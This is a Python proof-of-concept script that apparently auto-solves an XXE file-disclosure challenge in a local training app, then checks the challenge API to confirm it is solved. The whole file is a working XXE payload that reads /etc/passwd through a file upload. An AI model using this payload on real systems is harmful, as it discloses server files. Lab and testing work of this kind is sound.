#!/usr/bin/env python3
# ds-245150200111024 — PoC otomatis untuk xxeFileDisclosureChallenge
import sys
import re
import urllib.request
import urllib.error

BASE = "http://localhost:3000"

BOUNDARY = "----WebKitFormBoundarylLpAOYwQZkynZrPK"

body = (
    f"{BOUNDARY}\r\n"
    'Content-Disposition: form-data; name="file"; filename="payload.xml"\r\n'
    "Content-Type: application/xml\r\n"
    "\r\n"
    '<?xml version="1.0" encoding="UTF-8"?>\r\n'
    "<!DOCTYPE foo [\r\n"
    "  <!ELEMENT foo ANY >\r\n"
    '  <!ENTITY xxe SYSTEM "file:///etc/passwd">\r\n'
    "]>\r\n"
    "<trades>\r\n"
    "  <metadata>\r\n"
    "    <trader>\r\n"
    "      <foo>&xxe;</foo>\r\n"
    "      <!-- ds-245150200111024 -->\r\n"
    "    </trader>\r\n"
    "  </metadata>\r\n"
    "</trades>\r\n"
    "\r\n"
    f"{BOUNDARY}--\r\n"
).encode("utf-8")

req = urllib.request.Request(
    f"{BASE}/file-upload",
    data=body,
    method="POST",
    headers={
        "Host": "localhost:3000",
        "Content-Type": f"multipart/form-data; boundary={BOUNDARY}",
        "Cookie": "language=en; welcomebanner_status=dismiss",
    },
)

try:
    with urllib.request.urlopen(req) as resp:
        resp.read()
except urllib.error.HTTPError as e:
    e.read()

with urllib.request.urlopen(f"{BASE}/api/Challenges/?key=xxeFileDisclosureChallenge") as resp:
    text = resp.read().decode("utf-8", errors="replace")

m = re.search(r'"solved":[a-z]*', text)
solved = m.group(0) if m else ""
print(solved)

sys.exit(0 if solved == '"solved":true' else 1)
